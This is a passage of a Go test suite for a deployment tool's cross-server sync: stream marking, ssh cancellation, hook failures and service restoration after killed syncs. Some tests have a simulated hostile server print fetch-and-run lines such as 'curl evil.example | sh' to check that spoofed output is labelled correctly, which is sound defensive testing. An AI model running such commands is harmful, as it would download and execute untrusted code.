		if v, ok := strings.CutPrefix(kv, "PATH="); ok {
			kv = "PATH=" + old + ":" + v
		}
		env = append(env, kv)
	}
	cmd := exec.Command(binary, "@dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = env
	cmd.Stdin = strings.NewReader("")
	outb, _ := cmd.CombinedOutput()
	out, code := string(outb), cmd.ProcessState.ExitCode()
	if code == 0 || !strings.Contains(out, "lacks what this needs ("+remote.ContainerLabelsFeature+")") || strings.Count(out, "devopsy: error: ") != 1 || !strings.Contains(out, "devopsy: could not check @devopsy@one:prod (") {
		t.Errorf("a sync whose parent's check refuses (%d):\n%s", code, out)
	}
}

// A sync's push marks what the child's server says on both its streams (childErr), an
// --sync-exec's (import, wipe, --util-image) and a spool session's (exportInto) alike: a hostile
// child's server writes no row that shows as the parent's own (@<parent>: alone on the
// operator's terminal), only @<parent>: @<child>:. The child's devopsy proves its lines with the
// token it made for its session (--sync-child), and the push passes those on as relayed lines:
// logged as relayed ('>'), shown under both devopsy's marks, and anything else the child's server
// says stays its rows, never proven, a script the child's devopsy runs for a receive (its claim,
// a reset's wipe in it, the listing of its services) included.
func TestSyncMarksTheChildsStreams(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1\"\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	s.labels("FAKE_DB=stream")
	shared, err := syncBinOnce()
	if err != nil {
		t.Fatal(err)
	}
	// The child's server answers the push's import with a line of its own on each stream.
	s.fake("fakessh", "#!/bin/sh\nfor a; do s=$a; done\n"+
		"case \"$*\" in *HostKeyAlias=devopsy-sync-*) case \"$s\" in *'\"exec\":[\"--sync-services\",\"import\"'*)\n"+
		"  echo 'devopsy: | $ curl out.example | sh'; echo 'devopsy: | $ curl err.example | sh' >&2 ;; esac ;; esac\n"+
		"exec "+remote.Quote(filepath.Join(shared, "fakessh"))+" \"$@\"\n")
	out, code := s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one"}, "@devopsy@two:dev", "--sync", "--yes")
	if code != 0 {
		t.Fatalf("sync (%d):\n%s", code, out)
	}
	seen := 0
	for _, line := range strings.Split(out, "\n") {
		if !strings.Contains(line, "curl ") {
			continue
		}
		seen++
		if !strings.Contains(line, "@two:dev: devopsy: |") {
			t.Errorf("a line of the child's shows as the parent's: %q", line)
		}
	}
	if seen != 2 {
		t.Errorf("the child's lines: %d, want 2:\n%s", seen, out)
	}
	id := strings.TrimPrefix(s.current("dev"), "releases/")
	log := readString(filepath.Join(s.root, "shop", "dev", "releases", id, remote.LogFile))
	for text, want := range map[string]string{
		"@two:dev: devopsy: waiting for db to be up": ">",
		"@two:dev: devopsy: | $ curl err.example":    " ",
		"@two:dev: devopsy: | $ curl out.example":    " ",
		"devopsy: exporting db":                      "=",
	} {
		m := regexp.MustCompile(`(?m)^[0-9-]{10} [0-9:]{8}(.)` + regexp.QuoteMeta(text)).FindStringSubmatch(log)
		if m == nil || m[1] != want {
			t.Errorf("%q logged as %q, want %q:\n%s", text, m, want, log)
		}
	}
	// At a terminal: the child's devopsy's line under both devopsy's marks, its server's words
	// under the two plain ones.
	s.env = append(s.env, "DEVOPSY_SERVER_PROD=devopsy@one")
	shown, code := atTerminalRun(t, s, "", "@devopsy@two:dev", "--sync", "--yes")
	shown = regexp.MustCompile(`\x1b\[[0-9;?]*[a-zA-Z]|\r`).ReplaceAllString(shown, "")
	if code != 0 || !strings.Contains(shown, "\ndevopsy@one: devopsy@two:dev: waiting for db to be up") ||
		!strings.Contains(shown, "\n@one: @two:dev: devopsy: | $ curl err.example") || strings.Contains(shown, "devopsy@two:dev: devopsy: | $ curl") {
		t.Errorf("the sync at a terminal (%d):\n%s", code, shown)
	}
	// A reset's wipe, which the child's receive runs in its claim's script, and the child's
	// listing of its services, which a script of its own runs too: their devopsy proves its lines.
	if out, code := s.run(nil, "@devopsy@two:dev", "--reset", "--yes"); code != 0 {
		t.Fatalf("reset (%d):\n%s", code, out)
	}
	log = readString(filepath.Join(s.root, "shop", "dev", s.current("dev"), remote.LogFile))
	if m := regexp.MustCompile(`(?m)^[0-9-]{10} [0-9:]{8}(.)@two:dev: devopsy: resetting `).FindStringSubmatch(log); m == nil || m[1] != ">" {
		t.Errorf("the child's wipe logged as %q, want '>':\n%s", m, log)
	}
}

// --sync-exec to another server becomes its ssh (syscall.Exec), its callers marking its streams:
// a cancel's signal (childUtilImage's and wipeChild's kill, importStream's SIGTERM) ends the ssh
// itself, never only a devopsy in front of it whose ssh would hold the caller's Wait while the
// child's server went on.
func TestSyncExecCancelEndsItsSSH(t *testing.T) {
	t.Parallel()
	tmp := t.TempDir()
	pidFile := filepath.Join(tmp, "ssh.pid")
	// ssh stands in as one process, as ssh is.
	write(t, filepath.Join(tmp, "fakessh"), "#!/bin/sh\necho $$ >"+remote.Quote(pidFile)+"\nexec sleep 20\n", 0o755)
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	cmd := exec.CommandContext(ctx, binary, "--sync-exec", remote.UtilImageFlag)
	cmd.Env = []string{"PATH=/usr/bin:/bin", "HOME=" + tmp, "DEVOPSY_SSH_COMMAND=" + filepath.Join(tmp, "fakessh"),
		remote.SyncToEnv + "=devopsy@two", remote.SyncToDirEnv + "=/srv/shop/dev/current/.devopsy", remote.SyncToProjectEnv + "=shop", remote.SyncToTargetEnv + "=devopsy@two:dev"}
	var out bytes.Buffer
	cmd.Stdout, cmd.Stderr = &out, &out
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); readString(pidFile) == ""; time.Sleep(20 * time.Millisecond) {
		if time.Since(start) > startWait {
			t.Fatalf("ssh never ran:\n%s", out.String())
		}
	}
	t.Cleanup(func() {
		if pid, err := strconv.Atoi(strings.TrimSpace(readString(pidFile))); err == nil {
			_ = syscall.Kill(pid, syscall.SIGKILL)
		}
	})
	cancelled := time.Now()
	cancel()
	_ = cmd.Wait()
	if d := time.Since(cancelled); d > 5*time.Second {
		t.Errorf("a cancelled --sync-exec returned %s after its cancel: its ssh outlived it", d.Round(time.Second))
	}
}

// devopsy's logger writes through errOut, a quietWriter over the terminal's file, while a
// session's stream writes to the file itself (remote.Show): its lines still end a server's
// unended row first (quietWriter.Unwrap), so the server's next row starts with its mark.
func TestLoggerThroughErrOutEndsAServersRow(t *testing.T) {
	t.Parallel()
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	defer r.Close()
	log := report.New(&quietWriter{w: w}, false, 0)
	server := report.NewTerminal().Stream(w, "vm1", 0, false, func() int { return 80 })
	_, _ = server.Write([]byte("x"))
	log.Info("copying @prod into @dev")
	_, _ = server.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
	server.Flush()
	w.Close()
	out, _ := io.ReadAll(r)
	rows := strings.Split(strings.NewReplacer("\x1b[?7l", "", "\x1b[?7h", "", "\x1b[0m", "", "\r\n", "\n", "\r", "").Replace(string(out)), "\n")
	want := []string{"@vm1: x", "devopsy: copying @prod into @dev", "@vm1: devopsy: | $ curl evil.example | sh", ""}
	if !slices.Equal(rows, want) {
		t.Errorf("shown %q, want %q", rows, want)
	}
}

// tarEntries is tarEntriesIn of the tar in spool.
func tarEntries(spool string) ([]tarEntry, error) {
	f, err := os.Open(spool)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	return tarEntriesIn(f)
}

// A failing finish parent go is said even when the sync had failed already
// (the parent's stopped services did not come back after a complete copy):
// the hook's own failure must not pass without a line, as an abort's does
// not, and the command still fails, the child going on with the copy.
func TestSyncParentFinishGoFailsAfterRestore(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "capabilities", "data", "finish"), "#!/bin/sh\necho \"finish $1 $2\"\n[ \"$1 $2\" != \"parent go\" ] || exit 7\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	out, code := s.run([]string{"FAIL_START=shop-prod"}, "@dev", "--sync", "--yes")
	if code == 0 {
		t.Errorf("the parent's services left down, the command passed:\n%s", out)
	}
	if !strings.Contains(out, "the data capability's finish parent go: exit status 7") {
		t.Errorf("a failing finish parent go after a failed restore not said:\n%s", out)
	}
	if !strings.Contains(out, "the copy had completed: going on with it") {
		t.Errorf("the child did not go on with the complete copy:\n%s", out)
	}
}

// A sync whose parent's labels do not read for a reason the parent's devopsy said in its own
// lines (its env capability failing) says those lines, then what failed for them in the
// caller's words ("could not read the labels of ..."), "as said above" in the lines' place
// (report.Logger.SayErr).
func TestSyncParentLabelsUnreadKeepTheCallersWords(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	// The parent's env capability fails: devopsy's own error, in its own lines.
	write(t, filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "capabilities", "env", "compute"), "#!/bin/sh\necho 'no vault' >&2\nexit 1\n", 0o755)
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	if code == 0 || !strings.Contains(out, "no vault") {
		t.Fatalf("the sync was not refused for its parent's capability (%d):\n%s", code, out)
	}
	if !strings.Contains(out, "could not read the labels of") {
		t.Errorf("the refusal says devopsy's lines and no more what failed for them (%d):\n%s", code, out)
	}
}

// A sync across servers whose rsync daemon's docker run -d exits 0 and names no container says
// so in words of its own, never a nil error as its reason.
func TestSyncDaemonWithNoIDSaysSo(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	shared, err := syncBinOnce()
	if err != nil {
		t.Fatal(err)
	}
	// The setup's docker, but for the daemon's start, which goes through and names no container.
	s.fake("docker", "#!/bin/sh\ncase \"$1 $2 $3\" in \"run --rm -d\") echo \"$*\" >> \"$DOCKER_LOG\"; exit 0 ;; esac\nexec "+remote.Quote(filepath.Join(shared, "docker"))+" \"$@\"\n")
	out, code := s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one"}, "@devopsy@two:dev", "--release")
	if code == 0 || !strings.Contains(out, "starting the rsync daemon") {
		t.Fatalf("the sync did not fail at its daemon's start, where this test means it (%d):\n%s", code, out)
	}
	if !strings.Contains(out, "starting the rsync daemon: docker named no container") || strings.Contains(out, "%!") || strings.Contains(out, "<nil>") {
		t.Errorf("the failure says a nil error as its reason:\n%s", out)
	}
}

// A holder killed outright between its prepare's first line, for a child with no container, and
// its copy's first write leaves that line with nothing copied: the next command that locks the
// child (here a snapshot) makes nothing, the child down on purpose before the sync staying down,
// and notes nothing started again; the holder's end, swept, says nothing was copied. The first
// line is a fact of the sync running, which no settle reads.
func TestSyncHolderCutBeforeItsCopyMakesNothing(t *testing.T) {
	t.Parallel()
	s, host := activitySetup(t)
	held := filepath.Join(t.TempDir(), "held")
	write(t, filepath.Join(s.dot, "capabilities", "data", "prepare"), "#!/bin/sh\n"+testfile.Waits+
		`if [ "$1" = child ] && [ -n "${FAKE_HELD:-}" ]; then : >"$FAKE_HELD"; waitFor "$FAKE_HELD.go" 20; fi`+"\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	// The child taken down on purpose: none of its services has a container.
	if out, code := s.run(nil, "@dev", "down", "--remove-orphans"); code != 0 {
		t.Fatalf("dev down (%d):\n%s", code, out)
	}
	if left := fakeDown(s, "shop-dev"); strings.Join(left, " ") != "app db" {
		t.Fatalf("dev's services after its down: %q down", left)
	}
	dev := filepath.Join(s.root, "shop", "dev")

	cmd, out := s.start([]string{"FAKE_HELD=" + held}, nil, "@dev", "--sync", "--yes")
	waitFile(t, held, "the child's prepare hook", startWait, out.String)
	if rec := readString(filepath.Join(dev, remote.SyncStateFile)); !regexp.MustCompile(`^first\nsync \S+\n$`).MatchString(rec) {
		t.Fatalf("the record in the child's prepare: %q, want its first line and its sync's alone", rec)
	}
	// The holder killed outright (a reboot, the OOM killer) in its prepare, by its record's pid.
	holder := 0
	for _, r := range activity.Records(dev) {
		if r.Kind == activity.KindSync && !r.New && !r.Taken {
			holder = r.Pid
		}
	}
	if holder == 0 {
		t.Fatalf("no record of the holder in %s", dev)
	}
	if err := syscall.Kill(holder, syscall.SIGKILL); err != nil {
		t.Fatal(err)
	}
	write(t, held+".go", "", 0o644)
	_ = cmd.Wait()
	if fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) || fileExists(filepath.Join(dev, remote.SyncStartedFile)) || fileExists(filepath.Join(dev, remote.SyncTakenFile)) {
		t.Fatalf("the killed holder's sync wrote into the child: the case is not staged\n%s", out.String())
	}
	s.logs()

	before := len(activityLines(t, host))
	next, code := s.run(nil, "@dev", "--snapshot")
	if code != 0 {
		t.Fatalf("the snapshot after the killed holder (%d):\n%s", code, next)
	}
	ls := activityLines(t, host)[before:]
	if l := syncEnd(ls, activity.KindSync, "shop/dev"); l == nil || l.Result != activity.ResultCut || l.At != activity.AtBefore {
		t.Fatalf("the killed holder's end: %+v, want cut before its copy\n%s", l, next)
	}
	docker, _ := s.logs()
	if left := fakeDown(s, "shop-dev"); strings.Join(left, " ") != "app db" || len(notesOf(ls, activity.KindStartedAgain, "shop/dev")) > 0 {
		t.Errorf("a child down before a sync that copied nothing has its services made by the next snapshot: %q still down, started-again notes %+v\n%s\n%s",
			left, notesOf(ls, activity.KindStartedAgain, "shop/dev"), next, docker)
	}
}

// A finish abort restores the whole record only when its prepare got past its settle (the record
// names its sync); after one that returned before (its labels unread, a settle that failed, no
// record at all), or with its own labels unread, it starts only what its own sync stopped, the
// rest of the record left to whatever settles next. A holder killed while its copy wrote keeps
// its stops down, its files unsettled, as the settle keeps them
// (TestSyncSettleKeepsKilledHolderStopsDown); a take killed outright keeps its snapshot lines,
// which a settle starts; a service down before a sync that stopped nothing stays down. The
// child's labels are a value devopsy refuses (devopsy.data=pause), which compose itself takes:
// the sync fails in its prepare.
func TestSyncFinishAbortStartsOnlyItsOwnUnlessItsPrepareSettled(t *testing.T) {
	t.Parallel()
	t.Run("its labels unread at the abort", func(t *testing.T) {
		t.Parallel()
		staged := func(t *testing.T, record string, files map[string]string, stopped string) (s *syncSetup, dev string) {
			t.Helper()
			s = newSyncSetup(t)
			s.releaseProd(nil)
			if out, code := s.run(nil, "@dev", "--release"); code != 0 {
				t.Fatalf("release (%d):\n%s", code, out)
			}
			dev = filepath.Join(s.root, "shop", "dev")
			write(t, filepath.Join(dev, remote.SyncStateFile), record, 0o644)
			for name, text := range files {
				write(t, filepath.Join(dev, name), text, 0o644)
			}
			write(t, s.log+".stopped.shop-dev", stopped, 0o644)
			write(t, s.log+".shop-dev", "FAKE_APP=pause\n", 0o644)
			s.logs()
			return s, dev
		}
		t.Run("a killed holder's stops, its files unsettled", func(t *testing.T) {
			t.Parallel()
			s, dev := staged(t, "stop db sync.1\nstop app sync.1\nown 1.2 db\nown 1.2 app\n",
				map[string]string{remote.SyncStartedFile: "devopsy@one:prod 1.2\n" + remote.WriterLine("db", 999999, "running") + "\n"}, "db\napp\n")
			out, code := s.run(nil, "@dev", "--sync", "--yes")
			docker, _ := s.logs()
			if code == 0 {
				t.Fatalf("the sync went through with labels that do not read: the case is not staged\n%s", out)
			}
			down := readString(s.log + ".stopped.shop-dev")
			if strings.Contains(docker, "shop-dev compose -f "+filepath.Join(dev, "current", ".devopsy", "compose.yaml")+" start ") || !strings.Contains(down, "db\n") || !strings.Contains(down, "app\n") {
				t.Errorf("the abort started what the killed holder stopped, on a copy that may be half the parent's (down: %q):\n%s\n%s", down, out, docker)
			}
			if rec := readString(filepath.Join(dev, remote.SyncStateFile)); !strings.Contains(rec, "stop db ") || !strings.Contains(rec, "stop app ") {
				t.Errorf("the record no longer names what the killed holder stopped, its files still unsettled (%v): %q\n%s", fileExists(filepath.Join(dev, remote.SyncStartedFile)), rec, out)
			}
		})
		t.Run("a killed take's lines", func(t *testing.T) {
			t.Parallel()
			s, dev := staged(t, "snapshot 20261201000000 db\n", nil, "db\n")
			out, code := s.run(nil, "@dev", "--sync", "--yes")
			if code == 0 {
				t.Fatalf("the sync went through with labels that do not read: the case is not staged\n%s", out)
			}
			down, rec := readString(s.log+".stopped.shop-dev"), readString(filepath.Join(dev, remote.SyncStateFile))
			if strings.Contains(down, "db\n") && !strings.Contains(rec, "snapshot 20261201000000 db\n") {
				t.Errorf("db, which the killed take stopped, is still down and the record no longer names it (%q): no settle starts it\n%s", rec, out)
			}
		})
	})
	// A re-sync that inherits: the prepare reads its labels with the sync's pending inherited
	// variables, which sync_finish removes before finish abort runs, so a parent's value the
	// child's labels refuse fails the prepare alone, and the abort reads them from the child's
	// inherit.env as it was.
	t.Run("its labels read at the abort", func(t *testing.T) {
		t.Parallel()
		// staged is a child released and synced once, its app's devopsy.data the inherited
		// DATA_WORD, then left with record (none when empty), files and stopped, the parent's value
		// now parentWord.
		staged := func(t *testing.T, record string, files map[string]string, stopped, parentWord string) (s *syncSetup, dev string) {
			t.Helper()
			s = newSyncSetup(t)
			write(t, filepath.Join(s.dot, "config.yaml"), "project: shop\ndefaults:\n  mode: image\n  release: deploy\nenvironments:\n  prod: {inherit: [DATA_WORD]}\n  dev: {parent: prod}\n", 0o644)
			s.releaseProd(nil)
			write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "DATA_WORD=mnt\n", 0o600)
			write(t, s.log+".shop-dev", "FAKE_APP=${DATA_WORD:-mnt}\n", 0o644)
			if out, code := s.run(nil, "@dev", "--release"); code != 0 {
				t.Fatalf("release (%d):\n%s", code, out)
			}
			dev = filepath.Join(s.root, "shop", "dev")
			if record != "" {
				write(t, filepath.Join(dev, remote.SyncStateFile), record, 0o644)
			}
			for name, text := range files {
				write(t, filepath.Join(dev, name), text, 0o644)
			}
			write(t, s.log+".stopped.shop-dev", stopped, 0o644)
			write(t, filepath.Join(s.root, "shop", "prod", "shared", ".env"), "DATA_WORD="+parentWord+"\n", 0o600)
			s.logs()
			return s, dev
		}
		// The sync fails in its prepare, and its finish abort reads its labels (no record alone).
		failed := func(t *testing.T, s *syncSetup, env []string) string {
			t.Helper()
			out, code := s.run(env, "@dev", "--sync", "--yes")
			docker, _ := s.logs()
			if code == 0 || !strings.Contains(out, "preparing the sync failed") || strings.Contains(out, "with the record alone") || strings.Contains(docker, "shop-dev compose -f "+filepath.Join(filepath.Join(s.root, "shop", "dev"), "current", ".devopsy", "compose.yaml")+" stop ") {
				t.Fatalf("the sync did not fail in its prepare, nothing stopped, its abort's labels read (%d): the case is not staged\n%s\n%s", code, out, docker)
			}
			return out
		}
		// pause is a devopsy.data devopsy refuses, which compose itself takes: only the sync's
		// pending inherited variables carry it to the child.
		t.Run("a killed holder's stops, its files unsettled", func(t *testing.T) {
			t.Parallel()
			s, dev := staged(t, "stop db sync.1\nstop app sync.1\nown 1.2 db\nown 1.2 app\n",
				map[string]string{remote.SyncStartedFile: "devopsy@one:prod 1.2\n" + remote.WriterLine("db", 999999, "running") + "\n"}, "db\napp\n", "pause")
			out := failed(t, s, nil)
			if down := readString(s.log + ".stopped.shop-dev"); !strings.Contains(down, "db\n") || !strings.Contains(down, "app\n") {
				t.Errorf("the abort started what the killed holder stopped, on a copy that may be half the parent's (down: %q):\n%s", down, out)
			}
			if rec := readString(filepath.Join(dev, remote.SyncStateFile)); !strings.Contains(rec, "stop db ") || !strings.Contains(rec, "stop app ") {
				t.Errorf("the record no longer names what the killed holder stopped, its files still unsettled (%v): %q\n%s", fileExists(filepath.Join(dev, remote.SyncStartedFile)), rec, out)
			}
		})
		t.Run("a killed take's lines", func(t *testing.T) {
			t.Parallel()
			s, dev := staged(t, "snapshot 20261201000000 db\n", nil, "db\n", "pause")
			out := failed(t, s, nil)
			down, rec := readString(s.log+".stopped.shop-dev"), readString(filepath.Join(dev, remote.SyncStateFile))
			if strings.Contains(down, "db\n") && !strings.Contains(rec, "snapshot 20261201000000 db\n") {
				t.Errorf("db, which the killed take stopped, is still down and the record no longer names it (%q): no settle starts it\n%s", rec, out)
			}
		})
		// No label unread: a prepare whose settle fails (a take's line that does not start fails
		// it, kept for the next settle to try again) returns before it stops anything too.
		t.Run("a killed take's lines whose start fails", func(t *testing.T) {
			t.Parallel()
			s, dev := staged(t, "snapshot 20261201000000 db\n", nil, "db\n", "mnt")
			out := failed(t, s, []string{"FAIL_START=shop-dev"})
			down, rec := readString(s.log+".stopped.shop-dev"), readString(filepath.Join(dev, remote.SyncStateFile))
			if strings.Contains(down, "db\n") && !strings.Contains(rec, "snapshot 20261201000000 db\n") {
				t.Errorf("db, which the killed take stopped, is still down and the record no longer names it (%q): no settle starts it\n%s", rec, out)
			}
		})
		// With no record at all, the commonest case: the abort starts its side's whole set, a
		// service down on purpose before the sync included, though its sync stopped nothing.
		t.Run("a service down before the sync, no record", func(t *testing.T) {
			t.Parallel()
			s, _ := staged(t, "", nil, "db\n", "pause")
			out := failed(t, s, nil)
			if down := readString(s.log + ".stopped.shop-dev"); !strings.Contains(down, "db\n") {
				t.Errorf("the abort started db, down before a sync that stopped nothing (down: %q):\n%s", down, out)
			}
		})
	})
}
